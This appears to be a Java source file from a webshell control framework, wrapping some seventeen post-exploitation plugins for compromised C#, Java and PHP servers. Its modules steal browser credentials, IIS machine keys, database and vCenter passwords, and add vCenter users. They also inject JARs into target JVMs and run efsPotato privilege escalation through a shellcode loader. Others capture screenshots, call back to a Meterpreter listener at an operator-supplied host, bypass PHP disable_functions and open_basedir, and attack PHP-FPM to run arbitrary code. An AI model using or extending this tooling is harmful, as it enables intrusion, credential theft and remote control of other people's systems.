package core.web.plugin.impl;

import core.Encoding;
import core.imp.Payload;
import core.shell.ShellEntity;
import core.web.plugin.WebPlugin;
import core.web.session.AsyncTaskManager;
import core.web.session.ShellSession;
import java.awt.image.BufferedImage;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.Arrays;
import java.util.Base64;
import java.util.Collections;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import javax.imageio.ImageIO;
import util.http.ReqParameter;

/**
 * Headless WebPlugin adapters covering the remaining upstream desktop plugins across C#, Java, and PHP payloads,
 * grouped identically to {@code core.ui.component.PostExPluginHub}.
 */
public final class ExtendedDesktopPlugins {

    private ExtendedDesktopPlugins() {
    }

    public static List<WebPlugin> all() {
        return Arrays.<WebPlugin>asList(
                new SharpWebPlugin(),
                new ListMachineKeyPlugin(),
                new CSharpOaToolsPlugin(),
                new JavaOaToolsPlugin(),
                new EnumDbConnPlugin(),
                new JarLoaderPlugin(),
                new PetitPotamPlugin(),
                new ScreenPlugin(),
                new MeterpreterPlugin(),
                new ServletManagePlugin(),
                new FilterShellPlugin(),
                new BypassDisableFunctionsPlugin(),
                new ByPassOpenBasedirPlugin(),
                new PAttackFpmPlugin(),
                new PWebShellScanPlugin(),
                new PPsPlugin(),
                new PSuperServerPlugin()
        );
    }

    private static String str(Map<String, Object> m, String k, String def) {
        Object v = m == null ? null : m.get(k);
        if (v == null) return def;
        String s = String.valueOf(v);
        return s.isEmpty() ? def : s;
    }

    private static void putIfPresent(Map<String, Object> target, Map<String, Object> src, String srcKey, String dstKey) {
        if (src != null && src.get(srcKey) != null && !String.valueOf(src.get(srcKey)).isEmpty()) {
            target.put(dstKey, src.get(srcKey));
        }
    }

    public static final class SharpWebPlugin implements WebPlugin {
        @Override public String getId() { return "sharpweb"; }
        @Override public String getName() { return "浏览器凭据提取 (SharpWeb)"; }
        @Override public String getCategory() { return "credential"; }
        @Override public String getDescription() { return "内存加载 SharpWeb 提取目标 Chrome / Edge / Firefox / 360 等浏览器凭据与记录"; }
        @Override public List<String> getSupportedPayloads() { return Collections.singletonList("CSharpDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() {
            return Collections.singletonList(
                    WebPlugin.field("action", "执行步骤", "select", "load_and_run", true,
                            Arrays.asList("load_and_run", "load", "run"), null, null)
            );
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            String act = str(p, "action", "load_and_run");
            List<String> clicks = "load".equals(act) ? Collections.singletonList("loadButtonClick")
                    : ("run".equals(act) ? Collections.singletonList("runButtonClick")
                    : Arrays.asList("loadButtonClick", "runButtonClick"));
            return DesktopPluginDriver.runActions(s, "shells.plugins.csharp.SharpWeb", null, clicks, h);
        }
    }

    public static final class ListMachineKeyPlugin implements WebPlugin {
        @Override public String getId() { return "list_machine_key"; }
        @Override public String getName() { return "IIS MachineKey 提取 (ListMachineKey)"; }
        @Override public String getCategory() { return "credential"; }
        @Override public String getDescription() { return "读取 IIS 站点配置与注册表中的 ViewState validationKey / decryptionKey"; }
        @Override public List<String> getSupportedPayloads() { return Collections.singletonList("CSharpDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() { return Collections.emptyList(); }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            return DesktopPluginDriver.runActions(s, "shells.plugins.csharp.ListMachineKey", null,
                    Collections.singletonList("runButtonClick"), h);
        }
    }

    public static final class CSharpOaToolsPlugin implements WebPlugin {
        @Override public String getId() { return "oa_tools_cs"; }
        @Override public String getName() { return "OA / 中间件利用 (OaTools)"; }
        @Override public String getCategory() { return "app"; }
        @Override public String getDescription() { return "提取金蝶等常见 C# OA / 业务系统数据源与凭据配置"; }
        @Override public List<String> getSupportedPayloads() { return Collections.singletonList("CSharpDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() {
            return Collections.singletonList(
                    WebPlugin.field("action", "利用目标", "select", "KingdeeGetDbButtonClick", true,
                            Collections.singletonList("KingdeeGetDbButtonClick"), null, null)
            );
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            return DesktopPluginDriver.runActions(s, "shells.plugins.csharp.OaTools", null,
                    Collections.singletonList(str(p, "action", "KingdeeGetDbButtonClick")), h);
        }
    }

    public static final class JavaOaToolsPlugin implements WebPlugin {
        @Override public String getId() { return "oa_tools"; }
        @Override public String getName() { return "OA / 中间件利用 (OaTools)"; }
        @Override public String getCategory() { return "app"; }
        @Override public String getDescription() { return "致远/泛微/用友/HRMS/蓝凌/亿赛通/Weblogic/vCenter 一键提取配置、口令与后台管理"; }
        @Override public List<String> getSupportedPayloads() { return Collections.singletonList("JavaDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() {
            return Arrays.asList(
                    WebPlugin.field("action", "利用模块动作", "select", "SeeyonGetDbButtonClick", true, Arrays.asList(
                            "SeeyonGetDbButtonClick", "WeaverGetDbButtonClick", "WeaverGetAdminUserButtonClick",
                            "WeaverGetUserButtonClick", "YongYouGetDbButtonClick", "hrmsGetDbButtonClick",
                            "hrmsGetUserButtonClick", "EkpGetDbButtonClick", "EkpGetAdmindoButtonClick",
                            "EkpGetUserButtonClick", "EsafenetGetdbButtonClick", "EsafenetLoginButtonClick",
                            "WeblogicGetPassButtonClick", "WeblogicGetDbButtonClick", "vCenterGetDbbuttonClick",
                            "vCenterGetVmsbuttonClick", "vCenterGetHostsbuttonClick", "vCenterGetCookiebuttonClick",
                            "vCenterGetvmwSTSPasswordbuttonClick", "vCenterGetLdapInfobuttonClick", "vCenterAddUserbuttonClick"
                    ), null, null),
                    WebPlugin.field("vCenterUrl", "vCenter URL (仅 vCenter 需填)", "text", "", false, null, null, null),
                    WebPlugin.field("vCenterBase", "vCenter Base DN (可选)", "text", "", false, null, null, null),
                    WebPlugin.field("vCenterdcAccountDN", "vCenter DC Account DN (可选)", "text", "", false, null, null, null),
                    WebPlugin.field("vCenterdcAccountPassword", "vCenter DC 密码 (可选)", "text", "", false, null, null, null),
                    WebPlugin.field("vCenterWebUIUser", "vCenter 新增用户名 (可选)", "text", "", false, null, null, null),
                    WebPlugin.field("vCenterWebUIPass", "vCenter 新增密码 (可选)", "text", "", false, null, null, null)
            );
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            Map<String, Object> fields = new LinkedHashMap<String, Object>();
            putIfPresent(fields, p, "vCenterUrl", "vCenterUrlTextField");
            putIfPresent(fields, p, "vCenterBase", "vCenterBaseTextField");
            putIfPresent(fields, p, "vCenterdcAccountDN", "vCenterdcAccountDNTextField");
            putIfPresent(fields, p, "vCenterdcAccountPassword", "vCenterdcAccountPasswordTextField");
            putIfPresent(fields, p, "vCenterWebUIUser", "vCenterWebUIUserTextField");
            putIfPresent(fields, p, "vCenterWebUIPass", "vCenterWebUIPassTextField");
            return DesktopPluginDriver.runActions(s, "shells.plugins.java.OaTools", fields,
                    Collections.singletonList(str(p, "action", "SeeyonGetDbButtonClick")), h);
        }
    }

    public static final class EnumDbConnPlugin implements WebPlugin {
        @Override public String getId() { return "enum_db_conn"; }
        @Override public String getName() { return "枚举数据库连接信息 (EnumDatabaseConn)"; }
        @Override public String getCategory() { return "app"; }
        @Override public String getDescription() { return "从目标 JVM 运行时 DataSource / JNDI 中自动枚举 JDBC 连接串与账号密码"; }
        @Override public List<String> getSupportedPayloads() { return Collections.singletonList("JavaDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() { return Collections.emptyList(); }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            return DesktopPluginDriver.runActions(s, "shells.plugins.java.EnumDatabaseConn", null,
                    Collections.singletonList("enumDatabaseConnButtonClick"), h);
        }
    }

    public static final class JarLoaderPlugin implements WebPlugin {
        @Override public String getId() { return "jar_loader"; }
        @Override public String getName() { return "JAR 加载器 (JarLoader)"; }
        @Override public String getCategory() { return "execution"; }
        @Override public String getDescription() { return "向目标 JVM URLClassLoader 注入常用数据库驱动 JAR 或自定义本地 JAR 文件"; }
        @Override public List<String> getSupportedPayloads() { return Collections.singletonList("JavaDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() {
            return Arrays.asList(
                    WebPlugin.field("mode", "加载方式", "select", "db_driver", true,
                            Arrays.asList("db_driver", "upload_jar"), null, null),
                    WebPlugin.field("driverType", "内置数据库驱动", "select", "mysql", false,
                            Arrays.asList("mysql", "oracle", "sqlserver", "postgresql"), null, null),
                    WebPlugin.field("jarBase64", "自定义 JAR 文件 (mode=upload_jar)", "file_base64", "", false, null, null, null)
            );
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            String mode = str(p, "mode", "db_driver");
            Map<String, Object> fields = new LinkedHashMap<String, Object>();
            if ("upload_jar".equalsIgnoreCase(mode)) {
                String b64 = str(p, "jarBase64", "").trim();
                if (b64.isEmpty()) throw new IllegalArgumentException("请选择需要上传加载的 JAR 文件");
                byte[] jarBytes = Base64.getDecoder().decode(b64);
                Path tmp = Files.createTempFile("gsl5_jar_", ".jar");
                try {
                    Files.write(tmp, jarBytes);
                    fields.put("jarTextField", tmp.toAbsolutePath().toString());
                    return DesktopPluginDriver.runActions(s, "shells.plugins.java.JarLoader", fields,
                            Collections.singletonList("loadJarButtonClick"), h);
                } finally {
                    Files.deleteIfExists(tmp);
                }
            }
            fields.put("jarComboBox", str(p, "driverType", "mysql"));
            return DesktopPluginDriver.runActions(s, "shells.plugins.java.JarLoader", fields,
                    Collections.singletonList("loadDbJarButtonClick"), h);
        }
    }

    public static final class PetitPotamPlugin implements WebPlugin {
        @Override public String getId() { return "petit_potam"; }
        @Override public String getName() { return "权限提升 (PetitPotam)"; }
        @Override public String getCategory() { return "privilege"; }
        @Override public String getDescription() { return "通过 Java ShellcodeLoader 运行 PetitPotam EfsRpc 强制认证与提权命令"; }
        @Override public List<String> getSupportedPayloads() { return Collections.singletonList("JavaDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() {
            return Collections.singletonList(
                    WebPlugin.field("args", "参数 / 管道命令", "text", "cmd /c whoami", true, null, null, null)
            );
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            if ((h != null && h.isCancelled()) || Thread.currentThread().isInterrupted()) {
                Thread.currentThread().interrupt();
                throw new InterruptedException("任务已取消");
            }
            ShellEntity sh = s.ensureInitialized();
            Payload payload = sh.getPayloadModule();
            if (payload == null) {
                throw new IllegalStateException("Payload 未初始化");
            }
            String asset = payload.isX64()
                    ? "/shells/plugins/generic/assets/efsPotato-64.exe"
                    : "/shells/plugins/generic/assets/efsPotato-32.exe";
            byte[] pe;
            try (java.io.InputStream in = ExtendedDesktopPlugins.class.getResourceAsStream(asset)) {
                if (in == null) {
                    throw new IllegalStateException("内置资源缺失: " + asset);
                }
                pe = util.functions.readInputStreamAutoClose(in);
            }
            shells.plugins.java.ShellcodeLoader loader = new shells.plugins.java.ShellcodeLoader();
            loader.init(sh);
            String args = str(p, "args", "cmd /c whoami").trim();
            byte[] res = loader.runPe2("\"" + args + "\"", pe, 6000);
            String outText = res == null ? "" : Encoding.getEncoding(sh).Decoding(res);
            Map<String, Object> out = new LinkedHashMap<String, Object>();
            out.put("output", (outText == null || outText.trim().isEmpty())
                    ? "[!] 目标端未返回回显（efsPotato 执行无输出或宿主进程未返回）"
                    : outText);
            return out;
        }
    }

    public static final class ScreenPlugin implements WebPlugin {
        @Override public String getId() { return "screen"; }
        @Override public String getName() { return "屏幕截图 (Screen)"; }
        @Override public String getCategory() { return "recon"; }
        @Override public String getDescription() { return "捕获目标当前桌面屏幕截图并实时回传图片预览"; }
        @Override public List<String> getSupportedPayloads() { return Collections.singletonList("JavaDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() { return Collections.emptyList(); }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            if ((h != null && h.isCancelled()) || Thread.currentThread().isInterrupted()) {
                Thread.currentThread().interrupt();
                throw new InterruptedException("任务已取消");
            }
            ShellEntity sh = s.ensureInitialized();
            Payload payload = sh.getPayloadModule();
            if (payload == null) {
                throw new IllegalStateException("Payload 未初始化");
            }
            byte[] data = payload.evalFunc(null, "screen", new ReqParameter());
            Map<String, Object> out = new LinkedHashMap<String, Object>();
            if (data == null || data.length == 0) {
                out.put("output", "[!] 目标端未返回截图数据（payload.evalFunc(\"screen\") 返回空）");
                return out;
            }
            BufferedImage img = null;
            try {
                img = ImageIO.read(new ByteArrayInputStream(data));
            } catch (Exception ignored) {
            }
            if (img == null) {
                String msg = Encoding.getEncoding(sh).Decoding(data);
                String detail = (msg == null || msg.trim().isEmpty())
                        ? ("返回非图片数据 (" + data.length + " bytes)")
                        : msg.trim();
                out.put("output", "[!] 屏幕截图失败，目标端返回:\n" + detail);
                return out;
            }
            byte[] pngBytes = data;
            boolean isPng = data.length >= 8
                    && (data[0] & 0xFF) == 0x89
                    && data[1] == 0x50
                    && data[2] == 0x4E
                    && data[3] == 0x47;
            if (!isPng) {
                ByteArrayOutputStream baos = new ByteArrayOutputStream();
                ImageIO.write(img, "png", baos);
                pngBytes = baos.toByteArray();
            }
            out.put("imageBase64", Base64.getEncoder().encodeToString(pngBytes));
            out.put("width", img.getWidth());
            out.put("height", img.getHeight());
            out.put("bytes", pngBytes.length);
            out.put("output", String.format("[*] 截图采集完成 (%dx%d, %d bytes)",
                    img.getWidth(), img.getHeight(), pngBytes.length));
            return out;
        }
    }

    public static final class MeterpreterPlugin implements WebPlugin {
        @Override public String getId() { return "meterpreter"; }
        @Override public String getName() { return "Meterpreter 上线"; }
        @Override public String getCategory() { return "memshell"; }
        @Override public String getDescription() { return "加载并回连 MSF reverse_tcp / Meterpreter 监听端"; }
        @Override public List<String> getSupportedPayloads() { return Arrays.asList("JavaDynamicPayload", "PhpDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() {
            return Arrays.asList(
                    WebPlugin.field("host", "回连主机 IP", "text", "127.0.0.1", true, null, null, null),
                    WebPlugin.field("port", "回连端口", "text", "4444", true, null, null, null),
                    WebPlugin.field("action", "动作", "select", "load_and_go", true,
                            Arrays.asList("load_and_go", "load", "go"), null, null)
            );
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            ShellEntity sh = s.ensureInitialized();
            String cls = (sh.getPayload() != null && sh.getPayload().contains("Php"))
                    ? "shells.plugins.php.Meterpreter"
                    : "shells.plugins.java.Meterpreter";
            Map<String, Object> fields = new LinkedHashMap<String, Object>();
            fields.put("hostTextField", str(p, "host", "127.0.0.1"));
            fields.put("portTextField", str(p, "port", "4444"));
            String act = str(p, "action", "load_and_go");
            List<String> clicks = "load".equals(act) ? Collections.singletonList("loadButtonClick")
                    : ("go".equals(act) ? Collections.singletonList("goButtonClick")
                    : Arrays.asList("loadButtonClick", "goButtonClick"));
            return DesktopPluginDriver.runActions(s, cls, fields, clicks, h);
        }
    }

    public static final class ServletManagePlugin implements WebPlugin {
        @Override public String getId() { return "servlet_manage"; }
        @Override public String getName() { return "Servlet 管理 (ServletManage)"; }
        @Override public String getCategory() { return "memshell"; }
        @Override public String getDescription() { return "枚举当前容器内所有已注册 Servlet 及卸载指定恶意/冗余 Servlet"; }
        @Override public List<String> getSupportedPayloads() { return Collections.singletonList("JavaDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() {
            return Collections.singletonList(
                    WebPlugin.field("action", "操作", "select", "getAll", true,
                            Arrays.asList("getAll", "unLoad"), null, null)
            );
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            String method = "unLoad".equalsIgnoreCase(str(p, "action", "getAll"))
                    ? "unLoadServletButtonClick" : "getAllServletButtonClick";
            return DesktopPluginDriver.runActions(s, "shells.plugins.java.ServletManage", null,
                    Collections.singletonList(method), h);
        }
    }

    public static final class FilterShellPlugin implements WebPlugin {
        @Override public String getId() { return "filter_shell"; }
        @Override public String getName() { return "Filter 内存马管理 (FilterManger)"; }
        @Override public String getCategory() { return "other"; }
        @Override public String getDescription() { return "枚举并卸载 Tomcat/Jetty 容器内的 Filter 节点"; }
        @Override public List<String> getSupportedPayloads() { return Collections.singletonList("JavaDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() {
            return Collections.singletonList(
                    WebPlugin.field("action", "操作", "select", "getAll", true,
                            Arrays.asList("getAll", "remove"), null, null)
            );
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            String method = "remove".equalsIgnoreCase(str(p, "action", "getAll"))
                    ? "removeFilterButtonClick" : "getAllFilterButtonClick";
            return DesktopPluginDriver.runActions(s, "shells.plugins.java.FilterShell", null,
                    Collections.singletonList(method), h);
        }
    }

    public static final class BypassDisableFunctionsPlugin implements WebPlugin {
        @Override public String getId() { return "bypass_disable_functions"; }
        @Override public String getName() { return "禁用函数绕过 (BypassDisableFunctions)"; }
        @Override public String getCategory() { return "privilege"; }
        @Override public String getDescription() { return "支持 mem / env (LD_PRELOAD) / fpm / amc 四种 PHP disable_functions 绕过方式"; }
        @Override public List<String> getSupportedPayloads() { return Collections.singletonList("PhpDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() {
            return Arrays.asList(
                    WebPlugin.field("mode", "绕过模式", "select", "mem", true,
                            Arrays.asList("mem", "env", "fpm", "amc"), null, null),
                    WebPlugin.field("command", "执行命令", "text", "id", true, null, null, null),
                    WebPlugin.field("tempPath", "临时目录 / .so 路径 (可选)", "text", "/tmp", false, null, null, null)
            );
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            String mode = str(p, "mode", "mem").toLowerCase();
            String cmd = str(p, "command", "id");
            String cmdField, tmpField, action;
            if ("env".equals(mode)) {
                cmdField = "envCommandTextField"; tmpField = "envTempPathTextField"; action = "envRunButtonClick";
            } else if ("fpm".equals(mode)) {
                cmdField = "fpmCommandTextField"; tmpField = "fpmTempPathTextField"; action = "fpmRunButtonClick";
            } else if ("amc".equals(mode)) {
                cmdField = "amcCommandTextField"; tmpField = null; action = "amcRunButtonClick";
            } else {
                cmdField = "memCommandTextField"; tmpField = "memTempPathTextField"; action = "memRunButtonClick";
            }
            Map<String, Object> fields = new LinkedHashMap<String, Object>();
            fields.put(cmdField, cmd);
            if (tmpField != null) putIfPresent(fields, p, "tempPath", tmpField);
            ShellEntity sh = s.ensureInitialized();
            shells.plugins.php.PEvalCode peval = new shells.plugins.php.PEvalCode();
            peval.init(sh);
            fields.put("phpEvalCode", peval);
            return DesktopPluginDriver.runActions(s, "shells.plugins.php.BypassDisableFunctions", fields,
                    Collections.singletonList(action), h);
        }
    }

    public static final class ByPassOpenBasedirPlugin implements WebPlugin {
        @Override public String getId() { return "bypass_open_basedir"; }
        @Override public String getName() { return "绕过 open_basedir (ByPassOpenBasedir)"; }
        @Override public String getCategory() { return "privilege"; }
        @Override public String getDescription() { return "尝试绕过 PHP open_basedir 目录访问限制"; }
        @Override public List<String> getSupportedPayloads() { return Collections.singletonList("PhpDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() {
            return Collections.singletonList(
                    WebPlugin.field("autoExec", "自动注入绕过逻辑", "boolean", true, false, null, null, null)
            );
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            Map<String, Object> fields = Collections.<String, Object>singletonMap(
                    "autoExec", Boolean.parseBoolean(str(p, "autoExec", "true")));
            return DesktopPluginDriver.runActions(s, "shells.plugins.php.ByPassOpenBasedir", fields,
                    Collections.singletonList("bybassButtonClick"), h);
        }
    }

    public static final class PAttackFpmPlugin implements WebPlugin {
        @Override public String getId() { return "p_attack_fpm"; }
        @Override public String getName() { return "FastCGI / FPM 攻击 (AttackFPM)"; }
        @Override public String getCategory() { return "app"; }
        @Override public String getDescription() { return "向本地或内网 PHP-FPM FastCGI 服务发送构造数据包执行任意 PHP 代码"; }
        @Override public List<String> getSupportedPayloads() { return Collections.singletonList("PhpDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() {
            return Arrays.asList(
                    WebPlugin.field("fpmAddress", "FPM 地址", "text", "127.0.0.1:9000", true, null, null, null),
                    WebPlugin.field("scriptFile", "目标存在的 PHP 文件", "text", "/var/www/html/index.php", true, null, null, null),
                    WebPlugin.field("evalCode", "待执行 PHP 代码", "textarea", "<?php phpinfo(); ?>", true, null, null, null)
            );
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            Map<String, Object> fields = new LinkedHashMap<String, Object>();
            fields.put("fpmAddressTextField", str(p, "fpmAddress", "127.0.0.1:9000"));
            fields.put("scriptFileTextField", str(p, "scriptFile", ""));
            fields.put("evalCodeTextArea", str(p, "evalCode", "<?php phpinfo(); ?>"));
            return DesktopPluginDriver.runActions(s, "shells.plugins.php.PAttackFPM", fields,
                    Arrays.asList("loadButtonClick", "goButtonClick"), h);
        }
    }

    public static final class PWebShellScanPlugin implements WebPlugin {
        @Override public String getId() { return "p_webshell_scan"; }
        @Override public String getName() { return "WebShell 后门扫描 (WebShellScan)"; }
        @Override public String getCategory() { return "app"; }
        @Override public String getDescription() { return "扫描目标 Web 目录下的可疑 PHP 后门与风险函数调用"; }
        @Override public List<String> getSupportedPayloads() { return Collections.singletonList("PhpDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() {
            return Collections.singletonList(
                    WebPlugin.field("scanPath", "扫描路径", "text", ".", true, null, "例如 /var/www/html", null)
            );
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            Map<String, Object> fields = Collections.<String, Object>singletonMap("scanPathTextField", str(p, "scanPath", "."));
            return DesktopPluginDriver.runActions(s, "shells.plugins.php.PWebShellScan", fields,
                    Collections.singletonList("scanButtonClick"), h);
        }
    }

    public static final class PPsPlugin implements WebPlugin {
        @Override public String getId() { return "p_ps"; }
        @Override public String getName() { return "进程详情 (PPs)"; }
        @Override public String getCategory() { return "recon"; }
        @Override public String getDescription() { return "通过 PHP 原生接口枚举目标系统当前进程列表与参数"; }
        @Override public List<String> getSupportedPayloads() { return Collections.singletonList("PhpDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() { return Collections.emptyList(); }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            return DesktopPluginDriver.runActions(s, "shells.plugins.php.PPs", null,
                    Collections.singletonList("scanButtonClick"), h);
        }
    }

    public static final class PSuperServerPlugin implements WebPlugin {
        @Override public String getId() { return "p_super_server"; }
        @Override public String getName() { return "超级服务 (PSuperServer)"; }
        @Override public String getCategory() { return "other"; }
        @Override public String getDescription() { return "启动或停止 PHP SuperServer 内存常驻代理与脚本服务"; }
        @Override public List<String> getSupportedPayloads() { return Collections.singletonList("PhpDynamicPayload"); }
        @Override public List<Map<String, Object>> getSchemaFields() {
            return Arrays.asList(
                    WebPlugin.field("action", "动作", "select", "start", true, Arrays.asList("start", "stop"), null, null),
                    WebPlugin.field("host", "监听主机", "text", "127.0.0.1", false, null, null, null),
                    WebPlugin.field("port", "监听端口", "text", "1088", false, null, null, null)
            );
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p) throws Exception {
            return execute(s, p, null);
        }
        @Override public Map<String, Object> execute(ShellSession s, Map<String, Object> p, AsyncTaskManager.TaskHandle h) throws Exception {
            Map<String, Object> fields = new LinkedHashMap<String, Object>();
            putIfPresent(fields, p, "host", "hostTextField");
            putIfPresent(fields, p, "port", "portTextField");
            String method = "stop".equalsIgnoreCase(str(p, "action", "start")) ? "stopButtonClick" : "startButtonClick";
            return DesktopPluginDriver.runActions(s, "shells.plugins.php.PSuperServer", fields,
                    Collections.singletonList(method), h);
        }
    }
}
